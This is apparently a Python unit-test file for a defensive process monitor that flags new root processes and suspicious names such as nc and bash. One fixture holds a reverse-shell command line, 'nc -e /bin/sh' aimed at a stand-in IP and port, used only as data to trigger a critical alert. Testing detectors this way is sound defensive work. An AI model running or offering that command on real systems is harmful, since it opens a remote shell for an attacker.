import threading
import unittest
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

from loki_protection.process_monitor import ProcessMonitor


def _proc(pid, name, uid, cmdline=None, ppid=1):
    info = {"pid": pid, "name": name, "uids": SimpleNamespace(real=uid), "cmdline": cmdline or [name], "ppid": ppid}
    return SimpleNamespace(info=info)


def _make_monitor(**process_overrides):
    config = {
        "scan_interval_sec": 1,
        "process": {
            "enabled": True,
            "suspicious_names": ["nc", "bash", "python3"],
            "log_all_root_spawns": True,
            "alert_on_suspicious_only": True,
            **process_overrides,
        },
    }
    alert_manager = MagicMock()
    stop_event = threading.Event()
    monitor = ProcessMonitor(config, alert_manager, stop_event, logger=None)
    return monitor, alert_manager


class ProcessMonitorTest(unittest.TestCase):
    def test_baseline_scan_does_not_alert(self):
        monitor, alert_manager = _make_monitor()
        procs = [_proc(100, "sshd", 0), _proc(101, "nginx", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_new_non_root_process_ignored(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(200, "firefox", 1000)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_new_root_process_logs_info_event(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(300, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_called_once()
        kwargs = alert_manager.alert.call_args.kwargs
        self.assertEqual(kwargs["severity"], "info")
        self.assertEqual(kwargs["event_type"], "root_process_spawn")

    def test_suspicious_root_process_triggers_critical_alert(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(400, "nc", 0, cmdline=["/bin/nc", "-e", "/bin/sh", "198.51.100.1", "4444"])]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()

        self.assertEqual(alert_manager.alert.call_count, 2)  # info(全記録) + critical(不審)
        severities = [c.kwargs["severity"] for c in alert_manager.alert.call_args_list]
        self.assertIn("critical", severities)

    def test_known_pid_not_realerted(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(500, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.reset_mock()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        alert_manager.alert.assert_not_called()

    def test_dead_pid_pruned_from_known_pids(self):
        monitor, alert_manager = _make_monitor()
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        procs = [_proc(600, "cron", 0)]
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=procs):
            monitor._scan()
        self.assertIn(600, monitor._known_pids)
        with patch("loki_protection.process_monitor.psutil.process_iter", return_value=[]):
            monitor._scan()
        self.assertNotIn(600, monitor._known_pids)


if __name__ == "__main__":
    unittest.main()
